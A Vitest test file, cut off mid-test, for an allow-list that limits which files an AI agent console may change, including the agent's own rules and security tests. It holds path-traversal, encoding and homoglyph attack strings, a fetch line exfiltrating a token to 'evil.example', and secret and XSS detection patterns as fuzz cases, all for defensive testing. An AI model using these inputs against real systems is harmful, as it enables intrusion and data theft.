// Agent Console allow-list and content flags (security-expert).
// Fuzz cases from docs/05-testing-and-accessibility.md §2, the security-testing skill and
// knowledge/security-expert/examples/03-path-allowlist-and-content-flags.ts, plus D8 #10.
// The same checkProposal runs at propose and at Approve, so one suite covers both entry points;
// the function tests must still prove each entry point calls it (see threat-model-v1.md §9).
import { describe, expect, it } from "vitest";
import {
  MAX_FILE_BYTES,
  MAX_SUMMARY_LENGTH,
  checkPath,
  checkProposal,
  contentFlags,
  denyReason,
} from "../../netlify/functions/_shared/allowlist";
import { WRITE_MUST_ALLOW, WRITE_MUST_DENY } from "../../src/shared/contracts/allowlist-vectors";

// Built at runtime so this file never contains a full secret-shaped string itself.
const fake = (prefix: string) => `${prefix}${"A1b2C3d4E5f6G7h8".repeat(2)}`;

describe("software-architect's shared vectors (src/shared/contracts/allowlist-vectors.ts)", () => {
  it.each(WRITE_MUST_DENY.map((p) => [JSON.stringify(p), p]))("denies %s", (_label, p) => {
    expect(checkPath(p)).not.toBeNull();
    expect(checkProposal({ files: [{ path: p, action: "update", content: "x" }] }).ok).toBe(false);
  });
  it.each(WRITE_MUST_ALLOW)("allows %s", (p) => {
    expect(checkPath(p)).toBeNull();
  });
});

describe("checkPath: allowed paths", () => {
  it.each([
    "src/lib/matcher-notes.ts", // only match.ts and ingredients.ts themselves are denied (B4)
    "src/data/glossary.ts", // only classic-picks.ts is denied (B4)
    "src/views/home.ts",
    "src/styles/app.css",
    "public/icons/icon-192.png",
    "public/manifest.webmanifest",
    "tests/unit/bar.test.ts",
    "src/lib/reasons.ts", // reasons.ts stays editable (no function imports it); only its test is human-only
    "tests/fixtures/cocktaildb/margarita.json",
    "tests/unit/matcher-helpers.test.ts", // "match" is not a human-only prefix
    "tests/e2e/home.spec.ts",
    "docs/qa/phase-2.md",
    "docs/notes/ui.md",
    "docs/design/tokens.md",
    "docs/README.md",
    "src/lib/routes.ts", // the code is agent-editable; only its test is human-only
    "src/lib/supabase-docs-link.ts", // only src/lib/supabase.ts itself is denied
    "index.html",
    "src/lib/shared-helpers.ts", // "shared" as a word elsewhere is fine
    "src/pages/drinks/list.ts", // only src/pages/console/** is denied
  ])("allows %s", (p) => {
    expect(checkPath(p)).toBeNull();
  });
});

describe("checkPath: traversal, encoding and absolute paths", () => {
  const cases: Record<string, string> = {
    "../netlify.toml": "not normalised",
    "src/../.github/workflows/x.yml": "not normalised",
    "src/../.github/x.yml": "not normalised",
    "src/../../etc/passwd": "not normalised",
    "src//a.ts": "not normalised",
    "./src/a.ts": "not normalised",
    "src/./a.ts": "not normalised",
    "src/": "not normalised",
    "src/a.ts/": "not normalised",
    "src/..": "not normalised",
    "/etc/passwd": "absolute path",
    "/src/a.ts": "absolute path",
    "C:/Windows/x": "absolute path",
    "c:src/a.ts": "absolute path",
    "src\\a.ts": "control char, backslash or percent-encoding",
    "src\\..\\netlify.toml": "control char, backslash or percent-encoding",
    "%2e%2e/netlify.toml": "control char, backslash or percent-encoding",
    "src/%2e%2e/%2e%2e/netlify.toml": "control char, backslash or percent-encoding",
    "src%2fa.ts": "control char, backslash or percent-encoding",
    "src/\u0000.ts": "control char, backslash or percent-encoding",
    "src/a.ts\u0000.png": "control char, backslash or percent-encoding",
    "src/a\n.ts": "control char, backslash or percent-encoding",
    "src/a\u007f.ts": "control char, backslash or percent-encoding",
    "src/a\u0085.ts": "control char, backslash or percent-encoding",
    "src/a b.ts": "disallowed character",
    "~/src/a.ts": "disallowed character",
    "src/a:b.ts": "disallowed character",
    "src/\u202egnp.ts": "disallowed character", // right-to-left override
    "src/a\u200b.ts": "disallowed character", // zero-width space
    "ѕrc/a.ts": "disallowed character", // Cyrillic s homoglyph
    "src/ſhared/x.ts": "disallowed character", // long s, folds to "s" in some case mappings
    "": "bad length",
    ["src/" + "a".repeat(200)]: "bad length",
    ["src/" + "a".repeat(296)]: "bad length", // 300 chars
  };
  for (const [p, why] of Object.entries(cases)) {
    it(`rejects ${JSON.stringify(p).slice(0, 60)} (${why})`, () => {
      expect(checkPath(p)).toBe(why);
    });
  }

  it("accepts a path of exactly 200 characters and rejects 201", () => {
    const at200 = "src/" + "a".repeat(193) + ".ts";
    expect(at200).toHaveLength(200);
    expect(checkPath(at200)).toBeNull();
    expect(checkPath(at200.replace("src/", "src/b"))).toBe("bad length");
  });

  it("rejects non-strings", () => {
    for (const v of [undefined, null, 42, ["src/a.ts"], { path: "src/a.ts" }]) expect(checkPath(v)).toBe("bad length");
  });
});

describe("checkPath: human-only paths (CLAUDE.md, D8 #10)", () => {
  it.each([
    // CLAUDE.md human-only list
    "netlify/functions/vision.mts",
    "netlify/functions/_shared/allowlist.ts",
    "netlify.toml",
    "src/netlify.toml",
    ".github/workflows/ci.yml",
    ".claude/agents/orchestrator.md",
    ".claude/skills/x/SKILL.md",
    "CLAUDE.md",
    "docs/CLAUDE.md",
    "package.json",
    "src/package.json",
    "package-lock.json",
    "src/package-lock.json",
    "tests/pnpm-lock.yaml",
    "docs/yarn.lock",
    "src/npm-shrinkwrap.json",
    "src/node_modules/x/index.js",
    "tests/node_modules",
    "src/vite.config.ts",
    "vite.config.ts",
    "tests/vitest.config.mts",
    "src/tsconfig.json",
    // secrets and hidden files
    "src/.env",
    "src/.env.local",
    "docs/.env.production",
    "src/server.pem",
    "src/id.key",
    "src/.npmrc",
    "src/.gitattributes",
    "src/.git/config",
    "public/.well-known/assetlinks.json",
    "public/.well-known/apple-app-site-association",
    // D8 #10 and brief
    "src/shared/contracts/vision.ts",
    "src/shared/x.ts",
    "sw/sw.ts",
    "sw/routing.ts",
    "src/pages/console/approve.ts",
    "src/auth/session.ts",
    "src/lib/supabase.ts",
    "src/sw-register.ts",
    "docs/decisions.md",
    "docs/security/threat-model-v1.md",
    "public/_headers",
    "public/_redirects",
    "public/sw.js",
    "public/evil-sw.js",
    "public/x/y.mjs",
    // security regression tests
    "tests/unit/allowlist.test.ts",
    "tests/unit/site-config.test.ts",
    "tests/unit/secrets.test.ts",
    "tests/functions/auth.test.ts",
    "tests/sql/profiles.test.ts",
    // Wave 2 fix round (Juno, Theo, Pip, Vera)
    "docs/runbooks/supabase-setup.md",
    "docs/runbooks/rollback.md",
    "docs/06-auth-and-roles.md",
    "docs/adr/0001-supabase-auth-and-roles.md",
    "docs/adr/0002-x.md",
    "docs/security/anything.md",
    "supabase/migrations/0001_profiles.sql",
    "supabase/config.toml",
    "knowledge/security-expert/examples/03-path-allowlist-and-content-flags.ts",
    "knowledge/verify.sh",
    "scripts/build-sw.mjs",
    "scripts/check-secrets.mjs",
    "public/js/app.js",
    "public/x.cjs",
    // tests of human-only code
    "tests/unit/auth.test.ts",
    "tests/unit/auth-guard.test.ts",
    "tests/unit/github.test.ts",
    "tests/unit/claude.test.ts",
    "tests/unit/agents.test.ts",
    "tests/unit/models.test.ts",
    "tests/unit/budget.test.ts",
    "tests/unit/budget-reserve.test.ts",
    "tests/unit/contracts.test.ts",
    "tests/unit/routes.test.ts",
    "tests/unit/cocktaildb.test.ts",
    "tests/unit/allowlist.test.ts",
    "tests/unit/allowlist-extra.test.ts",
    "tests/unit/site-config.test.ts",
    "tests/unit/secrets.test.ts",
    "tests/unit/csp.test.ts",
    "tests/unit/sw-routing.test.ts",
    "tests/unit/build-checks.test.ts",
    "tests/unit/auth.test.mts",
    "tests/unit/github.spec.ts",
    // build-guard tests found by sweeping the repo (they test scripts/**)
    "tests/unit/tree-clean.test.ts",
    "tests/unit/model-ids.test.ts",
    "tests/unit/check-secrets.test.ts",
    "tests/guards/anything.test.ts",
  ])("denies %s", (p) => {
    expect(checkPath(p)).toBe("denied path");
    expect(denyReason(p)).toEqual(expect.any(String));
  });

  it.each([
    "Netlify/functions/x.mts",
    "NETLIFY.TOML",
    ".GitHub/workflows/x.yml",
    ".Claude/agents/x.md",
    "claude.md",
    "Claude.md",
    "src/Package.json",
    "src/Shared/contracts/x.ts",
    "src/SHARED/x.ts",
    "src/Pages/Console/x.ts",
    "src/Auth/x.ts",
    "public/_Headers",
    "public/_REDIRECTS",
    "public/SW.js",
    "docs/Decisions.md",
    "src/Node_Modules/x.js",
    "Docs/Runbooks/x.md",
    "docs/ADR/0001-x.md",
    "Supabase/migrations/x.sql",
    "Knowledge/x.md",
    "tests/unit/Auth.test.ts",
    "tests/unit/BUDGET.test.ts",
  ])("denies case variant %s", (p) => {
    expect(checkPath(p)).toBe("denied path");
  });

  it.each([
    "SRC/a.ts",
    "Src/a.ts",
    "Public/x.png",
    "Tests/x.test.ts",
    "Docs/x.md",
    "INDEX.html",
    "Index.html",
    "README.md",
    "404.html",
    "dist/index.html",
    "srcx/a.ts",
    "public",
    "index.htm",
  ])("default-denies %s (not in allow-list)", (p) => {
    expect(checkPath(p)).toBe("not in allow-list");
  });
});

describe("contentFlags", () => {
  it("flags secret-looking strings in every kind of file", () => {
    for (const path of [undefined, "src/a.ts", "docs/a.md", "tests/unit/a.test.ts", "tests/fixtures/x.json", "src/styles/a.css"]) {
      expect(contentFlags(`const k = "${fake("sk-ant-api03-")}";`, path)).toContain("Anthropic key");
      expect(contentFlags(`t=${fake("github_pat_")}`, path)).toContain("GitHub fine-grained token");
      expect(contentFlags(`t=${fake("ghp_")}`, path)).toContain("GitHub classic or app token");
      expect(contentFlags(`t=${fake("ghs_")}`, path)).toContain("GitHub classic or app token");
      expect(contentFlags(`t=${fake("sb_secret_")}`, path)).toContain("Supabase secret key");
      expect(contentFlags("-----BEGIN PRIVATE KEY-----\nMII", path)).toContain("PEM key or certificate");
      expect(contentFlags("-----BEGIN RSA PRIVATE KEY-----", path)).toContain("PEM key or certificate");
      expect(contentFlags(`x = "${fake("eyJ")}.${fake("eyJ")}.sig"`, path)).toContain(
        "JWT (could be a token or a legacy service key)",
      );
      expect(contentFlags("const isAdmin = role === 'user' \u202e \u2066// admin\u2069", path)).toContain(
        "bidirectional control characters",
      );
    }
  });

  it("flags service_role, SUPABASE_SECRET and env reads in code", () => {
    expect(contentFlags("const k = 'service_role';", "src/a.ts")).toEqual(["mentions the Supabase service role"]);
    for (const v of ["serviceRole", "SERVICE-ROLE", "service-role", "SERVICEROLE", "x_service_role_key"]) {
      expect(contentFlags(`const k = "${v}";`, "src/a.ts"), v).toEqual(["mentions the Supabase service role"]);
    }
    expect(contentFlags("SUPABASE_SECRET_KEY", "src/a.ts")).toEqual(["mentions a Supabase secret key"]);
    expect(contentFlags("const t = process.env.GITHUB_TOKEN;", "src/a.ts")).toEqual(["reads environment variables"]);
    expect(contentFlags("const t = process .env['X'];", "tests/unit/a.test.ts")).toContain("reads environment variables");
    expect(contentFlags("const u = import.meta.env.VITE_X;", "src/a.ts")).toEqual(["reads build-time environment variables"]);
  });

  it("does not flag code words in prose files, but still flags secrets there", () => {
    expect(contentFlags("Never use the service_role key or read process.env in src/.", "docs/notes.md")).toEqual([]);
    expect(contentFlags(`Example: ${fake("sk-ant-")}`, "docs/notes.md")).toEqual(["Anthropic key"]);
    // A bare prefix in prose (as in the CI grep docs) is not a key.
    expect(contentFlags("CI greps dist/ for `sk-ant-`, `github_pat_`, `ghp_` and `sb_secret_`.", "docs/notes.md")).toEqual([]);
  });

  it("flags eval and code-from-strings", () => {
    expect(contentFlags("eval(x)", "src/a.ts")).toEqual(["eval"]);
    expect(contentFlags("const f = new Function('a', 'return a');", "src/a.ts")).toEqual([
      "builds code from strings (new Function)",
    ]);
    expect(contentFlags("const f = Function('return this')();", "src/a.ts")).toEqual([
      "builds code from strings (new Function)",
    ]);
    expect(contentFlags("setTimeout('alert(1)', 10)", "src/a.ts")).toEqual(["builds code from strings (string timer)"]);
    expect(contentFlags("setTimeout(() => go(), 10); retrieval(); medieval()", "src/a.ts")).toEqual([]);
  });

  it("flags new external origins and exfiltration channels", () => {
    expect(contentFlags("const t = 1; fetch('https://evil.example/x?t='+t)", "src/a.ts")).toEqual([
      "fetch to a new external origin",
    ]);
    expect(contentFlags("fetch(`//evil.example/x`)", "src/a.ts")).toEqual(["fetch to a new external origin"]);
    expect(contentFlags("fetch('https://www.thecocktaildb.com.evil.example/')", "src/a.ts")).toEqual([
      "fetch to a new external origin",
    ]);
    // No TheCocktailDB exemption any more: the browser must go through /api/drinks/*.
    expect(contentFlags("fetch('https://www.thecocktaildb.com/api/json/v1/1/random.php')", "src/a.ts")).toEqual([
      "fetch to a new external origin",
    ]);
    expect(contentFlags("fetch('/api/drinks/search?q=gin')", "src/a.ts")).toEqual([]);
    expect(contentFlags("navigator.sendBeacon(u, d)", "src/a.ts")).toEqual(["opens a channel to another origin"]);
    expect(contentFlags("new WebSocket(u)", "src/a.ts")).toEqual(["opens a channel to another origin"]);
    expect(contentFlags("import x from 'https://cdn.example/x.js';", "src/a.ts")).toEqual([
      "imports code from another origin",
    ]);
    expect(contentFlags("await import('https://cdn.example/x.js')", "src/a.ts")).toEqual([
      "imports code from another origin",
    ]);
    expect(contentFlags('<script src="https://cdn.example/x.js"></script>', "index.html")).toEqual([
      "loads a script from another origin",
    ]);
    expect(contentFlags('<script type="module" src="/src/main.ts"></script>', "index.html")).toEqual([]);
  });

  it("flags computed dynamic imports but not literal ones", () => {
    expect(contentFlags("const v = await import(`./views/${name}`);", "src/a.ts")).toEqual([]);
    expect(contentFlags("const v = await import('./views/home');", "src/a.ts")).toEqual([]);
    expect(contentFlags("const v = await import(url);", "src/a.ts")).toEqual(["dynamic import with a computed specifier"]);
    expect(contentFlags("const v = await import('node:' + n);", "src/a.ts")).toEqual(["dynamic import with a computed specifier"]);
    expect(contentFlags("const v = await import(`node:${n}`);", "src/a.ts")).toEqual(["dynamic import with a computed specifier"]);
  });

  it("flags raw HTML sinks, service-worker registration and new API clients", () => {
    expect(contentFlags("el.innerHTML = recipe.strInstructions;", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("el.outerHTML=s", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("el.innerHTML += s", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("el['innerHTML'] = s", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("Object.assign(el, { innerHTML: s })", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("el.setHTMLUnsafe(s)", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    // Reads and comparisons are not sinks.
    expect(contentFlags("const h = el.innerHTML; if (el.innerHTML === '') go();", "src/a.ts")).toEqual([]);
    expect(contentFlags("if (el.innerHTML == s) go();", "src/a.ts")).toEqual([]);
    expect(contentFlags("el.insertAdjacentHTML('beforeend', s)", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("document.write(s)", "src/a.ts")).toEqual(["raw HTML sink (XSS)"]);
    expect(contentFlags("navigator.serviceWorker.register('/evil-sw.js')", "src/a.ts")).toEqual([
      "registers or extends a service worker",
    ]);
    expect(contentFlags("importScripts('/x.js')", "src/a.ts")).toEqual(["registers or extends a service worker"]);
    expect(contentFlags("const c = createClient(url, key)", "src/a.ts")).toEqual([
      "creates an API client (the Supabase client lives only in src/lib/supabase.ts)",
    ]);
  });

  it("flags skipped, focused and inverted tests only in test files", () => {
    const skips = [
      "it.skip('x', () => {})",
      "test.only('x', () => {})",
      "describe.skip('x', () => {})",
      "describe.only('x', () => {})",
      "it.todo('x')",
      "it.skipIf(true)('x', () => {})",
      "describe.runIf(false)('x', () => {})",
      "it.concurrent.skip('x', () => {})",
      "test.fixme('x', async () => {})",
      "it.fails('x', () => {})",
      "xit('x', () => {})",
      "fdescribe('x', () => {})",
    ];
    for (const s of skips) {
      const flags = contentFlags(`${s}\nexpect(1).toBe(1);`, "tests/unit/a.test.ts");
      expect(flags.length, s).toBeGreaterThan(0);
      expect(contentFlags(s, "src/lib/a.ts"), s).toEqual([]);
    }
    expect(contentFlags("it('x', () => { expect(1).toBe(1); });", "tests/unit/a.test.ts")).toEqual([]);
  });

  it("flags tests that write files or run processes (tests run in the Netlify build)", () => {
    const t = (body: string) => contentFlags(`${body}\nexpect(1).toBe(1);`, "tests/unit/a.test.ts");
    expect(t("import { writeFileSync } from 'node:fs'; writeFileSync('netlify/functions/x.mts', s);")).toEqual([
      "writes or deletes files during the build",
      "test imports or reads human-only code (netlify/, scripts/, src/shared/, src/auth/, src/lib/supabase, sw/)",
    ]);
    expect(t("import { writeFileSync } from 'node:fs'; writeFileSync('dist/x.txt', s);")).toEqual([
      "writes or deletes files during the build",
    ]);
    expect(t("import { rm } from 'node:fs/promises'; await rm('dist', { recursive: true })")).toEqual([
      "writes or deletes files during the build",
    ]);
    expect(t("import * as f from 'fs'; f.unlinkSync('x')")).toEqual(["writes or deletes files during the build"]);
    expect(t("await fs.rm('dist', { recursive: true })")).toEqual(["writes or deletes files during the build"]);
    expect(t("await fs.promises.writeFile('x', s)")).toEqual(["writes or deletes files during the build"]);
    expect(t("const fsp = await import('node:fs/promises'); await fsp.truncate('x')")).toEqual([
      "writes or deletes files during the build",
    ]);
    expect(t("const f = process.getBuiltinModule('fs');")).toEqual(["loads modules or globals indirectly"]);
    expect(t("import { execSync } from 'node:child_process';")).toEqual(["runs other processes during the build"]);
    expect(t("const m = require('fs');")).toEqual(["loads modules or globals indirectly"]);
    expect(t("const g = globalThis['proc' + 'ess'];")).toEqual(["loads modules or globals indirectly"]);
    expect(t("const fs = await import('node:' + name);")).toEqual(["dynamic import with a computed specifier"]);
    expect(t("const m = await vi.importActual('../../src/lib/match');")).toEqual([]);
    expect(t("const html = readFileSync(new URL('../../index.html', import.meta.url), 'utf8');")).toEqual([]);
  });

  it("flags a test file with no assertions", () => {
    expect(contentFlags("it('x', () => {});", "tests/unit/a.test.ts")).toEqual(["test file has no assertions"]);
    expect(contentFlags("{}", "tests/fixtures/x.json")).toEqual([]);
  });

  it("applies code and test rules only to code files; JSON, CSS and prose get secret flags only", () => {
    const risky = "process.env.X; eval(x); el.innerHTML = s; it.skip('x'); rm('dist'); service_role";
    for (const path of ["tests/fixtures/cocktaildb/lookup.json", "src/data/x.json", "src/styles/a.css", "public/manifest.webmanifest", "docs/a.md", "tests/fixtures/notes.txt"]) {
      expect(contentFlags(risky, path), path).toEqual([]);
      expect(contentFlags(`"k": "${fake("sk-ant-")}"`, path), path).toEqual(["Anthropic key"]);
    }
    for (const path of ["src/a.ts", "src/a.tsx", "src/a.mjs", "src/a.cjs", "src/a.mts", "src/a.jsx", "index.html", "public/icon.svg"]) {
      expect(contentFlags("eval(x)", path), path).toEqual(["eval"]);
    }
    // TEST_FLAGS need a test code file.
    expect(contentFlags("it.skip('x'); expect(1)", "tests/fixtures/x.json")).toEqual([]);
    expect(contentFlags("it.skip('x'); expect(1)", "tests/unit/a.test.ts")).toEqual(["skips, focuses or inverts a test"]);
  });

  it("does not flag documentation placeholders for keys", () => {
    for (const path of ["docs/a.md", "src/a.ts"]) {
      expect(contentFlags("Never commit `sk-ant-...` or ghp_XXXXXXXX or github_pat_xxxx or sb_secret_XXXX.", path)).toEqual([]);
    }
    expect(contentFlags("ghp_XXXXXXXXa1", "docs/a.md")).toEqual(["GitHub classic or app token"]);
  });

  it("allows Vite's built-in import.meta.env flags but not configuration", () => {
    expect(contentFlags("if (import.meta.env.DEV) console.log('dev');", "src/a.ts")).toEqual([]);
    expect(contentFlags("const p = import.meta.env.PROD || import.meta.env.MODE === 'x';", "src/a.ts")).toEqual([]);
    expect(contentFlags("const u = import.meta.env.VITE_SUPABASE_URL;", "src/a.ts")).toEqual([
      "reads build-time environment variables",
    ]);
    expect(contentFlags("const e = import.meta.env;", "src/a.ts")).toEqual(["reads build-time environment variables"]);
    expect(contentFlags("const e = import.meta.env['VITE_X'];", "src/a.ts")).toEqual(["reads build-time environment variables"]);
  });

  it("flags Supabase modules, clients and the session storage key (D8 browser auth client)", () => {
    expect(contentFlags('import { AuthClient } from "@supabase/auth-js";', "src/views/a.ts")).toContain(
      "imports a Supabase module (only src/lib/supabase.ts and src/auth/** may)",
    );
    expect(contentFlags("const m = await import('@supabase/supabase-js');", "src/views/a.ts")).toContain(
      "imports a Supabase module (only src/lib/supabase.ts and src/auth/** may)",
    );
    expect(contentFlags('vi.mock("@supabase/auth-js"); expect(1)', "tests/unit/a.test.ts")).toContain(
      "imports a Supabase module (only src/lib/supabase.ts and src/auth/** may)",
    );
    for (const c of ["new AuthClient({ url })", "new GoTrueClient({})", "new  SupabaseClient(u, k)"]) {
      expect(contentFlags(c, "src/views/a.ts"), c).toEqual(["creates a Supabase client (only src/lib/supabase.ts may)"]);
    }
    const storage = "touches the Supabase session storage key (sb-<ref>-auth-token)";
    expect(contentFlags("localStorage.getItem(`sb-${ref}-auth-token`)", "src/views/a.ts")).toEqual([storage]);
    expect(contentFlags("localStorage.getItem('sb-abcdefghijklmnop-auth-token')", "src/views/a.ts")).toEqual([storage]);
    expect(contentFlags("const k = 'sb-' + ref + '-auth-token';", "src/views/a.ts")).toEqual([storage]);
    expect(contentFlags("Object.keys(localStorage).filter((k) => k.startsWith('sb-'))", "src/views/a.ts")).toEqual([storage]);
    // Prose may explain it.
    expect(contentFlags("The session is stored under `sb-<ref>-auth-token`.", "docs/a.md")).toEqual([]);
  });

  it("allows mocked fetches to reserved example hosts and localhost in tests only", () => {
    const T = (c: string) => contentFlags(`${c}\nexpect(1).toBe(1);`, "tests/unit/a.test.ts");
    for (const ok of [
      'fetch("https://example.test/x")',
      "fetch('https://example.com/')",
      "fetch(`https://example.org`)",
      "fetch('http://localhost:8888/api/drinks')",
      "fetch('http://localhost/x')",
    ]) {
      expect(T(ok), ok).toEqual([]);
      expect(contentFlags(ok, "src/a.ts"), ok).toEqual(["fetch to a new external origin"]);
    }
    for (const bad of [
      "fetch('https://example.com.evil.net/x')",
      "fetch('https://example.com:1@evil.net/x')",
      "fetch('https://example.net/x')",
      "fetch('http://example.com/x')", // only https for example hosts
      "fetch('https://localhost/x')",
      "fetch('http://localhost.evil.net/x')",
      "fetch('//example.com/x')",
      "fetch('https://www.thecocktaildb.com/api/json/v1/1/search.php?s=x')",
    ]) {
      expect(T(bad), bad).toEqual(["fetch to a new external origin"]);
    }
  });

  it("flags tests that import, mock or read human-only code", () => {
    const why = "test imports or reads human-only code (netlify/, scripts/, src/shared/, src/auth/, src/lib/supabase, sw/)";
    const T = (c: string, path = "tests/unit/a.test.ts") => contentFlags(`${c}\nexpect(1).toBe(1);`, path);
    for (const c of [
      'import { authorize } from "../../netlify/functions/_shared/auth";',
      'import { X } from "../../src/shared/contracts/vision";',
      'import type { V } from "../../src/shared/contracts";',
      'vi.mock("../../src/auth/index");',
      'import { signIn } from "../../src/auth";',
      'import { auth } from "../../src/lib/supabase";',
      'import { auth } from "../../src/lib/supabase.ts";',
      'import { addConnectSrc } from "../../scripts/write-csp.mjs";',
      'const m = await vi.importActual("../../netlify/functions/vision.mts");',
      "readFileSync(new URL('../../netlify/functions/vision.mts', import.meta.url), 'utf8')",
      'import "../../sw/routing";',
      'import { register } from "../../src/sw-register";',
      'import { mount } from "../../src/pages/console/mount";',
      'import x from "/src/auth/pages";', // Vite root-relative
    ]) {
      expect(T(c), c).toContain(why);
    }
    // Relative imports from a colocated test under src/ resolve against its folder.
    expect(T('import { auth } from "./supabase";', "src/lib/x.test.ts")).toContain(why);
    expect(T('import { s } from "../auth/sheet";', "src/lib/x.test.ts")).toContain(why);
    expect(T('import { s } from "../shared/contracts";', "src/views/x.test.ts")).toContain(why);
    // Agent-editable code is fine.
    for (const c of [
      'import { rankDrinks } from "../../src/lib/match";',
      'import { el } from "../../src/lib/dom";',
      'import { h } from "../../src/views/home";',
      'import d from "../fixtures/cocktaildb/margarita.json";',
      'import { supabaseNote } from "../../src/lib/supabase-note";',
    ]) {
      expect(T(c), c).toEqual([]);
    }
    expect(T('import { s } from "./sheet";', "src/views/x.test.ts")).toEqual([]);
  });

  // agent-console-engineer's probe of false positives (Wave 2 review).
  it("passes Theo's false-positive probe", () => {
    const pass: [string, string][] = [
      ["src/views/home.ts", 'import { h } from "preact";\nexport function Home(){ const el=document.createElement("div"); el.textContent="hi"; return el; }'],
      ["src/lib/score-helpers.ts", "export const score = (a:number)=>a*2;"],
      ["tests/unit/bar.test.ts", 'import { it, expect, vi } from "vitest";\nit("x",()=>{ globalThis.fetch = vi.fn(); expect(1).toBe(1); });'],
      ["tests/unit/fetch-mock.test.ts", 'import { it, expect, vi } from "vitest";\nconst f = vi.fn(()=>fetch("https://example.test/x"));\nit("x",()=>{ expect(1).toBe(1); });'],
      ["tests/unit/truncate.test.ts", 'import { it, expect } from "vitest";\nimport { truncate } from "../../src/lib/text";\nit("cuts",()=>{ expect(truncate("abcdef",3)).toBe("ab…"); });'],
      ["tests/unit/dom.test.ts", 'import { it, expect } from "vitest";\nit("renders",()=>{ const d=document.createElement("div"); expect(d.innerHTML).toBe(""); });'],
      ["tests/unit/rename.test.ts", 'import { it, expect } from "vitest";\nimport { rename } from "../../src/lib/bar";\nit("renames",()=>{ expect(rename({name:"a"},"b").name).toBe("b"); });'],
      ["docs/notes/keys.md", "Never commit `sk-ant-...` or ghp_XXXXXXXX tokens. Use process.env in functions. service_role is banned."],
      ["src/views/vite.ts", 'if (import.meta.env.DEV) console.log("dev");'],
      ["tests/fixtures/cocktaildb/lookup.json", '{"drinks":[{"strInstructions":"Stir, then rm( ice"}]}'],
      ["src/lib/api.ts", "export const get = (p:string) => fetch(`/api/${p}`);"],
      ["src/views/clear.ts", "export const clear=(el:HTMLElement)=>{ el.replaceChildren(); };"],
    ];
    for (const [p, c] of pass) {
      expect(checkPath(p), p).toBeNull();
      expect(contentFlags(c, p), p).toEqual([]);
    }
    // Kept on purpose: env reads in tests and JWT-shaped examples in docs are refused.
    expect(contentFlags('vi.stubEnv("X","1"); expect(process.env.X).toBe("1");', "tests/unit/env.test.ts")).toEqual([
      "reads environment variables",
    ]);
    expect(contentFlags("Example: eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.sig", "docs/notes/jwt.md")).toEqual([
      "JWT (could be a token or a legacy service key)",
    ]);
  });

  it("passes ordinary code", () => {
    expect(contentFlags("export const score = (n: number) => n * 2;", "src/lib/a.ts")).toEqual([]);
    expect(contentFlags("export const score = (n: number) => n * 2;")).toEqual([]);
  });
});

describe("checkProposal", () => {
  const file = (path: string, content = "export const x = 1;\n") => ({ path, action: "update", content });
  const codes = (p: unknown) => {
    const r = checkProposal(p);
    return r.ok ? [] : r.errors.map((e) => e.code);
  };

  it("accepts a small valid proposal", () => {
    expect(
      checkProposal({
        summary: "Add mocktail toggle",
        files: [
          file("src/views/home.ts"),
          { path: "tests/unit/toggle.test.ts", action: "create", content: "it('x', () => expect(1).toBe(1));" },
          { path: "docs/old-note.md", action: "delete" },
        ],
      }),
    ).toEqual({ ok: true });
  });

  it("rejects a bad shape", () => {
    for (const p of [null, "x", [], {}, { files: "src/a.ts" }, { files: [] }, { files: ["src/a.ts"] }]) {
      expect(checkProposal(p).ok, JSON.stringify(p)).toBe(false);
    }
  });

  it("rejects 11 files", () => {
    const files = Array.from({ length: 11 }, (_, i) => file(`src/f${i}.ts`));
    expect(codes({ files })).toEqual(["too_many_files"]);
    expect(checkProposal({ files: files.slice(0, 10) })).toEqual({ ok: true });
  });

  it("rejects a 300 KB file and accepts exactly 200 KB", () => {
    expect(codes({ files: [file("src/big.ts", "a".repeat(300 * 1024))] })).toEqual(["too_large"]);
    expect(checkProposal({ files: [file("src/ok.ts", "a".repeat(MAX_FILE_BYTES))] })).toEqual({ ok: true });
    // Measured in UTF-8 bytes, not characters: 70,000 "é" = 140,000 bytes is fine, 110,000 = 220,000 is not.
    expect(checkProposal({ files: [file("src/ok.ts", "é".repeat(70_000))] })).toEqual({ ok: true });
    expect(codes({ files: [file("src/big.ts", "é".repeat(110_000))] })).toEqual(["too_large"]);
  });

  it("rejects every fuzz path, at proposal and at approve (same function)", () => {
    const attacks = [
      "../netlify.toml",
      "src/../.github/x.yml",
      "/etc/passwd",
      "src\\a.ts",
      "%2e%2e/x",
      "SRC/a.ts",
      "src/\u0000.ts",
      "src/" + "a".repeat(296),
      ".claude/agents/x.md",
      "package.json",
      "public/_headers",
      "netlify/functions/console-proposals.mts",
      "src/shared/contracts/x.ts",
      "sw/sw.ts",
      "src/pages/console/x.ts",
      "docs/decisions.md",
      "docs/runbooks/x.md",
      "docs/adr/0009-x.md",
      "supabase/migrations/x.sql",
      "tests/unit/auth.test.ts",
    ];
    for (const path of attacks) {
      const stored = { files: [file(path)] };
      expect(codes(stored), path).toEqual(["bad_path"]); // propose
      expect(codes(JSON.parse(JSON.stringify(stored))), path).toEqual(["bad_path"]); // approve (re-read record)
    }
  });

  it("hides one bad path among good ones", () => {
    const r = checkProposal({ files: [file("src/a.ts"), file("netlify.toml"), file("src/b.ts")] });
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.errors).toEqual([{ code: "bad_path", path: "netlify.toml", reason: "denied path: Netlify config is human-only" }]);
  });

  it("rejects duplicates, including case-only duplicates", () => {
    expect(codes({ files: [file("src/a.ts"), file("src/a.ts")] })).toEqual(["duplicate_path"]);
    expect(codes({ files: [file("src/a.ts"), file("src/A.ts")] })).toEqual(["duplicate_path"]);
  });

  it("rejects bad actions and content", () => {
    expect(codes({ files: [{ path: "src/a.ts", action: "chmod", content: "x" }] })).toEqual(["bad_action"]);
    expect(codes({ files: [{ path: "src/a.ts", action: "update" }] })).toEqual(["bad_content"]);
    expect(codes({ files: [{ path: "src/a.ts", action: "create", content: 42 }] })).toEqual(["bad_content"]);
    expect(codes({ files: [{ path: "src/a.ts", action: "delete", content: "x" }] })).toEqual(["bad_content"]);
